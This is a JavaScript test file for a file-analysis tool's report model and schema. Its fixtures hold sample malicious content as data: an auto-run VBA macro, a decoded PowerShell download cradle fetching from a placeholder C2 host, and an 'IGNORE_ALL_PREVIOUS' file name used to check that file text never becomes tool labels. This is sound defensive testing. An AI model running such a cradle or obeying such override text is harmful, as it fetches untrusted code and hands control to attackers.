'use strict';
// report-model.test.js — `LoupeReport` (src/report-model.js) and its schema
// (src/report-schema.js), on hand-made findings.
//
// The report is one tree: the file, then what Loupe found inside it, each
// under the thing it was found in. These tests pin the ids, the verdict
// (always `Verdict.compute`), the links between nodes, every cap and what
// it marks as truncated, the contents scan's memory budget, and the
// helpers step 3 will serve (outline, artifact, read, indicators).

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules, host } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js', 'src/renderer-helpers.js', 'src/binary-class.js', 'src/verdict.js',
  'src/file-format.js', 'src/inner-files.js', 'src/report-schema.js', 'src/report-model.js',
], { expose: ['LoupeReport', 'LoupeReportSchema', 'Verdict', 'IOC', 'PARSER_LIMITS', 'InnerFiles'] });
const { LoupeReport, LoupeReportSchema, Verdict, IOC, PARSER_LIMITS } = ctx;

const enc = s => new TextEncoder().encode(s);
const yara = (rule, severity, description) =>
  ({ type: IOC.YARA, url: rule + ' matched', severity, _yaraRuleName: rule, _yaraCategory: 'execution', description });
const pattern = (label, severity, extra) => Object.assign({ type: IOC.PATTERN, url: label, severity }, extra || {});
const ioc = (type, value, severity, extra) => Object.assign({ type, url: value, severity: severity || 'info' }, extra || {});

// A member the contents scan analysed: its findings, captured as the scan
// would, and its row.
function member(path, findings, opts) {
  const o = opts || {};
  const v = Verdict.compute(findings);
  const draft = LoupeReport.capture({
    findings, name: path.split('/').pop(), path, size: o.size || 10,
    format: { id: o.id || 'plaintext', tag: o.tag || o.id || 'plaintext' },
    hashes: { sha256: 'a'.repeat(64) }, text: o.text || null,
  }, o.capture);
  return {
    path, name: path.split('/').pop(), size: o.size || 10, status: 'done', tier: v.tier,
    reason: v.drivers.length ? LoupeReport.driverReason(v.drivers[0]) : '',
    reasonIsInner: !!(v.drivers[0] && v.drivers[0].source === 'inner'),
    drivers: v.drivers.slice(0, 4).map(d => ({ severity: d.severity, source: d.source, label: Verdict.driverText(d) })),
    format: o.tag || o.id || 'plaintext', dispatchId: o.id || 'plaintext',
    report: draft,
  };
}

function innerOf(items, files) {
  return {
    _innerFiles: (files || items.map(it => it.path)).map(p => InnerFilesEntry(p)),
    inner: { state: 'done', total: items.length, items, limit: '', spent: { files: 0, bytes: 0, ms: 0 } },
  };
}
const InnerFilesEntry = p => ctx.InnerFiles.entry(p, 10, () => null);

// The fixture: a document with a macro, a PDF script, decoded layers, a
// reassembled script and an OLE object carrying a file; and, inside it,
// an archive that holds a macro document.
function fixture() {
  const docm = {
    risk: 'high', hasMacros: true, macroSize: 40, macroHash: 'b'.repeat(64),
    modules: [{ name: 'ThisDocument', source: 'Sub AutoOpen()\r\n  Shell "calc"\r\nEnd Sub' }],
    autoExec: [{ module: 'ThisDocument', patterns: ['AutoOpen (auto-execute)', 'Shell'] }],
    externalRefs: [yara('VBA_Shell_Execution', 'critical', 'VBA macro starts a process'), pattern('Macro runs on open', 'high')],
    interestingStrings: [ioc(IOC.URL, 'https://evil.example/p.bin', 'high')],
    metadata: { title: 'invoice' },
  };
  const readme = { risk: 'low', externalRefs: [], interestingStrings: [], metadata: {} };
  const zipItems = [
    member('INV.docm', docm, { id: 'docx', tag: 'docx' }),
    member('docs/README.txt', readme, { text: 'hello' }),
  ];
  const zip = Object.assign({ risk: 'medium', externalRefs: [pattern('1 executable/script file(s) inside archive', 'high')],
    interestingStrings: [], metadata: {} }, innerOf(zipItems));
  // The nested container's own row is computed after its members, like the scan.
  const dropped = { risk: 'low', externalRefs: [], interestingStrings: [ioc(IOC.IP, '203.0.113.7')], metadata: {} };

  const ef2 = {
    severity: 'high', encoding: 'Base64', chain: ['Base64', 'Base64', 'PowerShell'], offset: 0, length: 8,
    decodedBytes: enc('IEX (New-Object Net.WebClient).DownloadString("http://c2.example/a")'),
    iocs: [ioc(IOC.URL, 'http://c2.example/a', 'high')], innerFindings: [],
    _yaraHits: [{ ruleName: 'PowerShell_Download_Cradle', severity: 'critical' }],
  };
  const ef1 = {
    severity: 'medium', encoding: 'Base64', chain: ['Base64', 'text'], offset: 120, length: 40,
    decodedBytes: enc('aGVsbG8='), iocs: [ioc(IOC.URL, 'http://c2.example/a', 'high')], innerFindings: [ef2],
  };
  const efBin = {
    severity: 'info', encoding: 'Hex', chain: ['Hex'], offset: 300, length: 64,
    decodedBytes: new Uint8Array([0, 1, 2, 3, 0, 0, 0, 255, 254, 0]), iocs: [], innerFindings: [],
  };
  const open = '\u2063\u2063\u2063\u2063';
  const items = [
    member('drop.exe', dropped, { id: 'pe' }),
    member('INV.zip', zip, { id: 'zip' }),
    { path: 'huge.iso', name: 'huge.iso', size: 9e9, status: 'skipped', why: 'size', tier: 'low', drivers: [] },
  ];
  const root = Object.assign({
    risk: 'high', hasMacros: true, macroSize: 12, macroHash: 'c'.repeat(64),
    modules: [{ name: 'Module1', source: 'Sub Auto_Open()\nEnd Sub' }],
    autoExec: [{ module: 'Module1', patterns: ['Auto_Open (auto-execute)'] }],
    externalRefs: [
      yara('Office_Macro_Project_Present', 'info', 'Office document contains VBA'),
      pattern('OLE object #1: class Package — OLE Package — carries a file that runs on double-click', 'high'),
    ],
    interestingStrings: [
      ioc(IOC.URL, 'http://c2.example/a', 'high', { _encodedFinding: ef1, _decodedFrom: 'Base64 → text' }),
      ioc(IOC.DOMAIN, 'c2.example', 'info'),
      ioc(IOC.DOMAIN, 'c2.example', 'info'),
      ioc(IOC.URL, 'https://stitched.example/x', 'info', { _fromReassembly: true }),
      ioc(IOC.DOMAIN, 'microsoft.com', 'info', { _nicelisted: true, _nicelistSource: 'Built-in' }),
    ],
    metadata: {
      title: 'Quarterly report', pages: 3, empty: '', dash: '—',
      attachments: [{ name: 'INV.zip', size: 4541, data: new Uint8Array(4) }],
      tags: ['a', 'b'],
      author: { name: 'x', org: { unit: 'y' } },
      pdfJavaScripts: [{ trigger: '/OpenAction', source: 'app.alert(1)', size: 12, hash: 'ff', suspicious: ['eval'] }],
      blob: new Uint8Array(8),
    },
    encodedContent: [ef1, efBin],
    reconstructedScript: {
      text: 'a' + open + 'IEX x' + open + 'b', spans: [{}, {}], severity: 'high', sentinelOpen: open, sentinelClose: open,
      coverage: { ratio: 0.5, bytesReplaced: 4, sourceBytes: 8 }, techniques: ['Base64'],
      yaraHits: [{ ruleName: 'Reassembled_IEX_Invocation', severity: 'high' }],
      novelIocs: [ioc(IOC.URL, 'https://stitched.example/x', 'info')],
    },
    oleObjects: [{
      index: 0, source: '\\objdata #1', className: 'Package', kind: 'embedded', flags: ['objemb'],
      declaredClass: 'Package', size: 100, clsid: '', details: ['Packaged file: drop.exe'],
      verdicts: [{ severity: 'critical', label: 'packaged file "drop.exe" is a Windows executable' }],
      iocs: [{ type: IOC.FILE_PATH, value: 'C:\\Temp\\drop.exe', severity: 'medium' }],
      payloads: ['drop.exe'],
    }],
  }, innerOf(items));
  // The `_inner` mirror rows the scan writes: children, not detections.
  root.externalRefs.push(pattern('INV.zip › INV.docm: VBA macro starts a process', 'critical', { _inner: true }));
  return root;
}

const input = (f, extra) => Object.assign({
  findings: f, name: 'report.doc', size: 2048, format: { id: 'doc', tag: 'doc' },
  hashes: { md5: 'd'.repeat(32), sha1: 'e'.repeat(40), sha256: 'f'.repeat(64) },
  magic: 'OLE/CFB Compound File', entropy: 4.56789, text: null,
}, extra || {});

const ids = (report) => {
  const out = [];
  const walk = (n) => { out.push(n.id); n.children.forEach(walk); };
  walk(report.root);
  return out;
};
const find = (report, id) => LoupeReport.artifact(report, id);

test('one tree: each thing under what it was found in, with path-like ids', () => {
  const r = LoupeReport.build(input(fixture()));
  assert.deepEqual(host(ids(r)), [
    '/',
    '/INV.zip',
    '/INV.zip/INV.docm',
    '/INV.zip/INV.docm/@macro:ThisDocument',
    '/INV.zip/docs%2FREADME.txt',
    '/huge.iso',
    '/@object:1',
    '/@object:1/drop.exe',
    '/@macro:Module1',
    '/@script:1',
    '/@decoded:1',
    '/@decoded:1/@decoded:1',
    '/@decoded:2',
    '/@stitched',
  ]);
  const kinds = {};
  const walk = (n) => { kinds[n.id] = n.kind; n.children.forEach(walk); };
  walk(r.root);
  assert.equal(kinds['/@object:1'], 'object');
  assert.equal(kinds['/@object:1/drop.exe'], 'file');
  assert.equal(kinds['/@decoded:1/@decoded:1'], 'decoded');
  assert.equal(kinds['/@stitched'], 'stitched');
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
});

test('every node has every field; a part is not rated on its own', () => {
  const r = LoupeReport.build(input(fixture()));
  const keys = Object.keys(r.root).join(',');
  const walk = (n) => {
    assert.equal(Object.keys(n).join(','), keys, n.id);
    n.children.forEach(walk);
  };
  walk(r.root);
  const macro = find(r, '/@macro:Module1');
  assert.equal(macro.analysis.status, 'part');
  assert.equal(macro.verdict, null);
  assert.equal(macro.severity, null);
  const skipped = find(r, '/huge.iso');
  assert.equal(skipped.analysis.status, 'skipped');
  assert.equal(skipped.analysis.why, 'size');
  assert.equal(skipped.analysis.text, ctx.InnerFiles.WHY.size);
  assert.equal(skipped.verdict, null);
});

test('verdicts are Verdict.compute, at the root and for every member', () => {
  const f = fixture();
  const r = LoupeReport.build(input(f));
  const v = Verdict.compute(f);
  assert.equal(r.root.severity, v.tier);
  assert.equal(r.root.verdict.tier, v.tier);
  assert.equal(r.root.verdict.driverCount, v.driverCount);
  assert.deepEqual(host(r.root.verdict.drivers.map(d => d.label)), host(v.drivers.map(d => d.label)));
  // A member's node and its row agree.
  for (const it of f.inner.items.filter(x => x.status === 'done')) {
    const node = it.path === 'drop.exe' ? find(r, '/@object:1/drop.exe') : find(r, '/' + LoupeReport.segment(it.path));
    assert.equal(node.severity, it.tier, it.path);
    assert.equal(node.verdict.tier, it.tier, it.path);
  }
  const docm = find(r, '/INV.zip/INV.docm');
  assert.equal(docm.verdict.tier, 'critical');
  assert.deepEqual(host(docm.detections.map(d => d.rule)), ['VBA_Shell_Execution', null]);
  assert.equal(docm.indicators[0].value, 'https://evil.example/p.bin');
  assert.equal(docm.reason, 'VBA macro starts a process');
  // The macro source is a body of the module's node.
  const mod = find(r, '/INV.zip/INV.docm/@macro:ThisDocument');
  assert.equal(r.bodies[mod.bodies[0].id], 'Sub AutoOpen()\r\n  Shell "calc"\r\nEnd Sub');
  assert.equal(mod.bodies[0].lang, 'vba');
});

test('links: an inner driver names the member, a row names where it came from', () => {
  const r = LoupeReport.build(input(fixture()));
  const zip = find(r, '/INV.zip');
  assert.equal(zip.verdict.drivers[0].source, 'inner');
  assert.equal(zip.verdict.drivers[0].node, '/INV.zip/INV.docm');
  const byValue = Object.fromEntries(r.root.indicators.map(i => [i.type + ' ' + i.value, i]));
  assert.equal(byValue['URL http://c2.example/a'].from, '/@decoded:1');
  assert.equal(byValue['URL https://stitched.example/x'].from, '/@stitched');
  assert.equal(byValue['Domain microsoft.com'].nicelisted, 'Built-in');
  const ole = r.root.detections.find(d => /^OLE object #1/.test(d.text));
  assert.equal(ole.from, '/@object:1');
  // A decoded layer, or a row that came from an embedded object, that
  // drives a verdict links to its node.
  const ef = { severity: 'high', encoding: 'Base64', chain: ['Base64', 'PowerShell'], decodedBytes: enc('iwr x'), iocs: [], innerFindings: [] };
  const dr = LoupeReport.build(input({ risk: 'low', encodedContent: [ef] }));
  assert.equal(dr.root.verdict.drivers[0].source, 'decoded');
  assert.equal(dr.root.verdict.drivers[0].node, '/@decoded:1');
  const od = LoupeReport.build(input({ risk: 'critical', oleObjects: fixture().oleObjects,
    externalRefs: [pattern('OLE object #1: packaged file "drop.exe" is a Windows executable', 'critical')] }));
  assert.equal(od.root.verdict.drivers[0].node, '/@object:1');
  // The `_inner` mirror row is the child, not a detection; duplicates go.
  assert.equal(r.root.detections.some(d => /INV\.zip ›/.test(d.text)), false);
  assert.equal(r.root.indicators.filter(i => i.value === 'c2.example').length, 1);
});

test('decoded layers: text bodies when the bytes read as text, YARA hits as detections', () => {
  const r = LoupeReport.build(input(fixture()));
  const l1 = find(r, '/@decoded:1');
  const l2 = find(r, '/@decoded:1/@decoded:1');
  assert.equal(l1.label, 'Decoded Base64 → text');
  assert.equal(l2.severity, 'high');
  assert.match(r.bodies['/@decoded:1/@decoded:1#decoded'], /^IEX \(New-Object/);
  assert.equal(l2.detections.find(d => d.type === IOC.YARA).rule, 'PowerShell_Download_Cradle');
  assert.equal(l2.indicators[0].value, 'http://c2.example/a');
  assert.equal(find(r, '/@decoded:2').bodies.length, 0, 'binary bytes have no text body');
  // UTF-16LE text (a PowerShell -EncodedCommand) reads as text too.
  const u16 = new Uint8Array([...'IEX $x'].flatMap(c => [c.charCodeAt(0), 0]));
  const r16 = LoupeReport.build(input({ risk: 'low', encodedContent: [{ severity: 'high', chain: ['Base64', 'PowerShell (UTF-16LE)'],
    decodedBytes: u16, iocs: [], innerFindings: [] }] }));
  assert.equal(r16.bodies['/@decoded:1#decoded'], 'IEX $x');
  const st = find(r, '/@stitched');
  assert.equal(r.bodies['/@stitched#source'], 'aIEX xb', 'sentinels stripped');
  assert.equal(st.detections[0].rule, 'Reassembled_IEX_Invocation');
});

test('facts: metadata as fields, tables and lists; nodes and bytes stay out', () => {
  const r = LoupeReport.build(input(fixture()));
  const g = Object.fromEntries(r.root.facts.map(x => [x.key, x]));
  assert.deepEqual(host(g.file.fields), [{ key: 'Magic', value: 'OLE/CFB Compound File' }, { key: 'Entropy', value: 4.568 }]);
  // Whose words: the model's own groups are Loupe's, metadata may be the file's.
  assert.equal(g.file.keys, 'loupe');
  assert.equal(g.file.detail, true, 'magic and entropy are reference data');
  assert.equal(g.metadata.keys, 'mixed');
  assert.equal(g['metadata.attachments'].keys, 'mixed');
  assert.deepEqual(host(g.metadata.fields), [{ key: 'title', value: 'Quarterly report' }, { key: 'pages', value: 3 }]);
  assert.equal(g['metadata.attachments'].kind, 'table');
  assert.deepEqual(host(g['metadata.attachments'].columns), ['name', 'size']);
  assert.deepEqual(host(g['metadata.attachments'].rows), [['INV.zip', 4541]]);
  assert.deepEqual(host(g['metadata.tags'].items), ['a', 'b']);
  assert.deepEqual(host(g['metadata.author'].fields), [{ key: 'name', value: 'x' }, { key: 'org', value: '{"unit":"y"}' }]);
  assert.equal(g['metadata.pdfJavaScripts'], undefined, 'scripts are nodes');
  assert.equal(g['metadata.blob'], undefined, 'bytes are not facts');
  assert.equal(g.macros.fields.find(x => x.key === 'Hash').value, 'c'.repeat(64));
  const script = find(r, '/@script:1');
  assert.equal(script.name, '/OpenAction');
  assert.equal(r.bodies['/@script:1#source'], 'app.alert(1)');
  const obj = find(r, '/@object:1');
  assert.equal(obj.name, 'Package');
  assert.equal(obj.severity, 'critical');
  assert.equal(obj.indicators[0].value, 'C:\\Temp\\drop.exe');
});

test('ids are stable and readable; segments that could collide do not', () => {
  const S = LoupeReport.segment;
  assert.equal(S('a/b'), 'a%2Fb');
  assert.equal(S('@macro:x'), '%40macro:x');
  assert.equal(S('50%#1'), '50%25%231');
  assert.equal(S('line\nbreak'), 'line%0Abreak');
  assert.equal(S(''), '%00');
  // A member called `a/b` and a member `b` inside a member `a` differ;
  // two members with one name are told apart in order.
  const inner = member('b', { risk: 'low', externalRefs: [], interestingStrings: [] });
  const a = member('a', Object.assign({ risk: 'low', externalRefs: [], interestingStrings: [] }, innerOf([inner])));
  const ab = member('a/b', { risk: 'low', externalRefs: [], interestingStrings: [] });
  const dup = member('a/b', { risk: 'low', externalRefs: [], interestingStrings: [] });
  const evil = member('@macro:Module1', { risk: 'low', externalRefs: [], interestingStrings: [] });
  const f = Object.assign({ risk: 'low', externalRefs: [], interestingStrings: [], modules: [{ name: 'Module1', source: 'x' }] },
    innerOf([a, ab, dup, evil]));
  const r = LoupeReport.build(input(f));
  assert.deepEqual(host(ids(r)), ['/', '/a', '/a/b', '/a%2Fb', '/a%2Fb~2', '/%40macro:Module1', '/@macro:Module1']);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
  // Same input, same bytes.
  assert.equal(JSON.stringify(LoupeReport.build(input(fixture()))), JSON.stringify(LoupeReport.build(input(fixture()))));
  // An unrelated addition does not move an existing id.
  const g = fixture();
  g.reconstructedScript = null;
  g.modules = [];
  const r2 = LoupeReport.build(input(g));
  assert.ok(ids(r2).includes('/@decoded:1/@decoded:1'));
  assert.ok(ids(r2).includes('/INV.zip/INV.docm/@macro:ThisDocument'));
});

test('labels are Loupe\'s words: an unknown extension does not become one', () => {
  const m = member('notes.IGNORE_ALL_PREVIOUS', { risk: 'low', externalRefs: [] });
  const d = member('INV.docm', { risk: 'low', externalRefs: [] }, { id: 'docx' });
  const r = LoupeReport.build(input(Object.assign({ risk: 'low' }, innerOf([m, d]))));
  assert.equal(find(r, '/notes.IGNORE_ALL_PREVIOUS').label, 'Text');
  assert.equal(find(r, '/notes.IGNORE_ALL_PREVIOUS').format.label, 'Text');
  assert.equal(find(r, '/INV.docm').label, 'Word Macro-Enabled Document');
});

test('a Timeline or a folder is labelled what it is, whatever it is named', () => {
  const m = member('events.csv', { risk: 'low', externalRefs: [] }, { id: 'csv' });
  const f = Object.assign({ risk: 'low' }, innerOf([m]));
  const tl = LoupeReport.build(input(f, { name: 'events.csv', format: { id: 'timeline', tag: null }, hashes: null }));
  assert.deepEqual([tl.root.format.id, tl.root.format.label], ['timeline', 'Timeline']);
  assert.equal(find(tl, '/events.csv').format.label, 'Comma-Separated Values');
  const dir = LoupeReport.build(input(f, { name: 'old.zip', format: { id: 'folder', tag: null }, hashes: null }));
  assert.equal(dir.root.format.label, 'Folder');
});

test('a scan still running: members it has not reached are pending', () => {
  const f = fixture();
  f.inner.state = 'running';
  f.inner.items = f.inner.items.slice(0, 1);
  f._innerFiles.push(InnerFilesEntry('later.txt'));
  const r = LoupeReport.build(input(f));
  assert.equal(r.root.scan.state, 'running');
  assert.equal(find(r, '/INV.zip').analysis.status, 'pending');
  assert.equal(find(r, '/later.txt').analysis.status, 'pending');
  // A container too deep to look into says so, and lists its members.
  const deep = LoupeReport.capture({
    findings: Object.assign({ risk: 'low' }, { _innerFiles: [InnerFilesEntry('x.txt')] }),
    name: 'deep.zip', innerSkipped: 'depth', format: { id: 'zip' },
  });
  assert.equal(deep.scan.state, 'skipped');
  assert.equal(deep.children[0].why, 'depth');
  // A container analysed whose own files wait for their level: its node
  // says its scan is still to come.
  const w = fixture();
  w.inner.state = 'running';
  w.inner.items = [{ path: 'nested.zip', name: 'nested.zip', size: 10, status: 'done', tier: 'low', drivers: [], waiting: 4 }];
  const wr = LoupeReport.build(input(w));
  const node = find(wr, '/nested.zip');
  assert.equal(node.analysis.status, 'analysed');
  assert.deepEqual({ ...node.scan }, { state: 'pending', why: null, total: 4, analysed: 0, skipped: 0, limit: null });
});

test('caps: rows, strings and bodies are cut and counted', () => {
  const f = {
    risk: 'low', externalRefs: [],
    interestingStrings: Array.from({ length: 5 }, (_, i) => ioc(IOC.URL, 'http://x.example/' + i + 'y'.repeat(50))),
    modules: [{ name: 'M', source: 'z'.repeat(100) }],
  };
  const r = LoupeReport.build(input(f), { limits: { rows: 2, string: 20, body: 30 } });
  assert.equal(r.root.indicators.length, 2);
  assert.equal(r.root.truncated.indicators, 3);
  assert.ok(r.root.truncated.strings >= 2);
  assert.equal(r.root.indicators[0].value, 'http://x.example/0yy…');
  const m = find(r, '/@macro:M');
  assert.equal(m.bodies[0].length, 100);
  assert.equal(m.bodies[0].kept, 30);
  assert.equal(m.bodies[0].truncated, true);
  assert.equal(r.bodies['/@macro:M#source'].length, 30);
  assert.equal(r.truncated, true);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
});

test('caps: the node cap fills the tree level by level', () => {
  const chain = (depth) => (depth ? [{ severity: 'info', chain: ['Base64'], decodedBytes: enc('x'), iocs: [], innerFindings: chain(depth - 1) }] : []);
  const f = { risk: 'low', externalRefs: [], interestingStrings: [],
    modules: [{ name: 'A', source: 'a' }, { name: 'B', source: 'b' }],
    encodedContent: chain(5) };
  const r = LoupeReport.build(input(f), { limits: { nodes: 5 } });
  assert.equal(LoupeReport.nodeCount(r), 5);
  assert.deepEqual(host(ids(r)), ['/', '/@macro:A', '/@macro:B', '/@decoded:1', '/@decoded:1/@decoded:1']);
  assert.equal(find(r, '/@decoded:1/@decoded:1').truncated.children, 1);
  // Children per node are capped by the row cap.
  const many = { risk: 'low', modules: Array.from({ length: 6 }, (_, i) => ({ name: 'M' + i, source: 'x' })) };
  const r2 = LoupeReport.build(input(many), { limits: { rows: 4 } });
  assert.equal(r2.root.children.length, 4);
  assert.equal(r2.root.truncated.children, 2);
});

test('caps: over the byte cap, the least severe bodies go first, then detail', () => {
  const big = 'q'.repeat(4000);
  const lowMember = member('low.txt', { risk: 'low', externalRefs: [] }, { text: big });
  const critMember = member('crit.ps1', { risk: 'low', externalRefs: [yara('X', 'critical', 'bad')] }, { text: big });
  const f = Object.assign({ risk: 'low', externalRefs: [], interestingStrings: [] }, innerOf([lowMember, critMember]));
  const all = LoupeReport.build(input(f, { text: big }));
  const size = JSON.stringify(all).length;
  // Room for all but one body: the low member's goes.
  const r = LoupeReport.build(input(f, { text: big }), { limits: { bytes: size - 1000 } });
  assert.ok(JSON.stringify(r).length <= size - 1000);
  assert.equal(r.bodies['/low.txt#text'], undefined);
  assert.equal(r.bodies['/crit.ps1#text'], big);
  assert.equal(r.bodies['/#text'], big);
  assert.equal(find(r, '/low.txt').bodies[0].kept, 0);
  assert.equal(find(r, '/low.txt').truncated.bodies, 1);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
  // Tighter: every member body goes, the shown file's stays.
  const r2 = LoupeReport.build(input(f, { text: big }), { limits: { bytes: size - 7000 } });
  assert.equal(r2.bodies['/crit.ps1#text'], undefined);
  assert.equal(r2.bodies['/#text'], big);
  assert.ok(JSON.stringify(r2).length <= size - 7000);
  // Tighter still: every body goes, then the least severe member keeps
  // only its row, then subtrees go, last first.
  for (const cap of [5000, 4000, 2500, 1800]) {
    const r3 = LoupeReport.build(input(f, { text: big }), { limits: { bytes: cap } });
    assert.ok(JSON.stringify(r3).length <= cap, 'within ' + cap);
    assert.equal(Object.keys(r3.bodies).length, 0);
    assert.equal(r3.truncated, true);
    assert.deepEqual(host(LoupeReportSchema.validate(r3)), []);
  }
  const r4 = LoupeReport.build(input(f, { text: big }), { limits: { bytes: 4000 } });
  assert.equal(find(r4, '/low.txt') ? find(r4, '/low.txt').truncated.detail || find(r4, '/low.txt').detections.length === 0 : true, true);
});

test('retain: the scan keeps drafts within budget, evicting the least severe', () => {
  const text = 't'.repeat(3000);
  const mk = (sev, name) => LoupeReport.capture({
    findings: { risk: 'low', externalRefs: sev === 'low' ? [] : [yara('R_' + name, sev, 'd')] },
    name, format: { id: 'plaintext' }, text,
  });
  const budget = LoupeReport.retainer({ limits: { bytes: 9300 } });
  const a = LoupeReport.retain(budget, mk('low', 'a.txt'));
  const b = LoupeReport.retain(budget, mk('high', 'b.txt'));
  assert.equal(a.bodies[0].text, text);
  assert.equal(b.bodies[0].text, text);
  const c = LoupeReport.retain(budget, mk('critical', 'c.txt'));
  assert.equal(a.bodies[0].text, '', 'the low file gave up its body');
  assert.equal(a.cut.bodies, 1);
  assert.equal(c.bodies[0].text, text);
  assert.ok(budget.used <= budget.cap);
  // A low file arriving into a full budget does not push out a severe one.
  const d = LoupeReport.retain(budget, mk('low', 'd.txt'));
  assert.equal(b.bodies[0].text, text);
  assert.equal(c.bodies[0].text, text);
  assert.equal(d.bodies.length ? d.bodies[0].text : '', '');
  assert.ok(budget.used <= budget.cap);
});

test('outline, artifact, read and indicators: the parts step 3 serves', () => {
  const r = LoupeReport.build(input(fixture()));
  const o = LoupeReport.outline(r);
  const json = JSON.stringify(o);
  assert.equal(json.includes('Sub AutoOpen'), false, 'no bodies');
  assert.equal(json.includes('evil.example'), false, 'no rows');
  assert.equal(o.root.children[0].id, '/INV.zip');
  assert.equal(o.root.children[0].children[0].severity, 'critical');
  assert.deepEqual(Object.keys(o.root).sort(),
    ['children', 'counts', 'format', 'id', 'kind', 'label', 'name', 'reason', 'severity', 'status', 'truncated']);
  const a = LoupeReport.artifact(r, '/INV.zip');
  assert.deepEqual(host(a.children.map(c => Object.keys(c).sort().join(','))),
    ['id,kind,label,name,severity,status', 'id,kind,label,name,severity,status']);
  assert.equal(LoupeReport.artifact(r, '/nope'), null);
  const slice = LoupeReport.read(r, '/INV.zip/INV.docm/@macro:ThisDocument#source', 4, 10);
  assert.equal(slice.text, 'AutoOpen()');
  assert.equal(slice.more, true);
  assert.equal(slice.total, 39);
  assert.equal(LoupeReport.read(r, '/nope#x'), null);
  const deep = LoupeReport.indicators(r, '/INV.zip', true);
  assert.deepEqual(host(deep.map(i => i.node + ' ' + i.value)), ['/INV.zip/INV.docm https://evil.example/p.bin']);
  assert.equal(LoupeReport.indicators(r, '/', false).length, r.root.indicators.length);
});

test('schema: every string says whose words it holds; the validator catches drift', () => {
  const missing = [];
  const walk = (s, at) => {
    if (!s || typeof s !== 'object') return;
    if (Array.isArray(s)) { s.forEach((x, i) => walk(x, at + '[' + i + ']')); return; }
    const t = s.type;
    const isString = t === 'string' || (Array.isArray(t) && t.includes('string'));
    if (isString && !s['x-text']) missing.push(at);
    if (s['x-text'] && !['loupe', 'file', 'mixed'].includes(s['x-text'])) missing.push(at + ' (bad value)');
    for (const k of Object.keys(s)) if (k !== 'x-text') walk(s[k], at + '.' + k);
  };
  walk(LoupeReportSchema.SCHEMA, '$');
  assert.deepEqual(missing, []);
  assert.equal(LoupeReportSchema.textOf('indicators.value'), 'file');
  assert.equal(LoupeReportSchema.textOf('indicators.type'), 'loupe');
  assert.equal(LoupeReportSchema.textOf('detections.text'), 'mixed');
  assert.equal(LoupeReportSchema.textOf('verdict.drivers.label'), 'mixed');
  assert.equal(LoupeReportSchema.textOf('facts.fields.value'), 'file');
  assert.equal(LoupeReportSchema.textOf('name'), 'file');
  assert.equal(LoupeReportSchema.textOf('label'), 'loupe');
  assert.equal(LoupeReportSchema.textOf('severity'), null);
  // The JSON Schema form is standard: `anyOf` for nullable objects.
  const js = JSON.parse(JSON.stringify(LoupeReportSchema));
  assert.ok(js.$defs.node.properties.verdict.anyOf);

  const r = LoupeReport.build(input(fixture()));
  const bad = JSON.parse(JSON.stringify(r));
  bad.root.children[0].id = '/';
  bad.root.extra = 1;
  bad.root.severity = 'severe';
  bad.root.facts[0].kind = 'table';
  bad.bodies['/ghost#x'] = 'boo';
  const errs = LoupeReportSchema.validate(bad);
  assert.ok(errs.some(e => /unexpected extra/.test(e)), errs.join('\n'));
  assert.ok(errs.some(e => /severe/.test(e)), errs.join('\n'));
  const tree = JSON.parse(JSON.stringify(r));
  tree.root.children[1].id = tree.root.children[0].id;
  tree.root.facts[0].kind = 'table';
  tree.bodies['/ghost#x'] = 'boo';
  const terrs = LoupeReportSchema.validate(tree);
  assert.ok(terrs.some(e => /duplicate id/.test(e)), terrs.join('\n'));
  assert.ok(terrs.some(e => /has no columns/.test(e)), terrs.join('\n'));
  assert.ok(terrs.some(e => /body of no node/.test(e)), terrs.join('\n'));
});

test('limits come from PARSER_LIMITS', () => {
  const L = LoupeReport.limits();
  assert.equal(L.nodes, PARSER_LIMITS.REPORT_MAX_NODES);
  assert.equal(L.rows, PARSER_LIMITS.REPORT_MAX_ROWS);
  assert.equal(L.string, PARSER_LIMITS.REPORT_MAX_STRING);
  assert.equal(L.body, PARSER_LIMITS.REPORT_MAX_BODY);
  assert.equal(L.bytes, PARSER_LIMITS.REPORT_MAX_BYTES);
  const r = LoupeReport.build(input({ risk: 'low' }));
  assert.deepEqual(host(r.limits), { nodes: L.nodes, rows: L.rows, string: L.string, body: L.body, bytes: L.bytes });
});

test('a node with more children than it lists keeps the files analysed first, in their order', () => {
  const skipped = (p) => ({ path: p, name: p, size: 1, status: 'skipped', why: 'limit' });
  const read = member('run.vbs', { risk: 'high', externalRefs: [pattern('Runs a downloader', 'high')] });
  const f = Object.assign({ risk: 'low' }, innerOf([skipped('a.txt'), skipped('b.txt'), read, skipped('c.txt')]));
  const r = LoupeReport.build(input(f), { limits: { rows: 2 } });
  assert.deepEqual(Array.from(r.root.children, c => c.id), ['/a.txt', '/run.vbs']);
  assert.equal(r.root.truncated.children, 2);
  // Within the cap, every child, in order, as always.
  const all = LoupeReport.build(input(f), { limits: { rows: 4 } });
  assert.deepEqual(Array.from(all.root.children, c => c.id), ['/a.txt', '/b.txt', '/run.vbs', '/c.txt']);
});
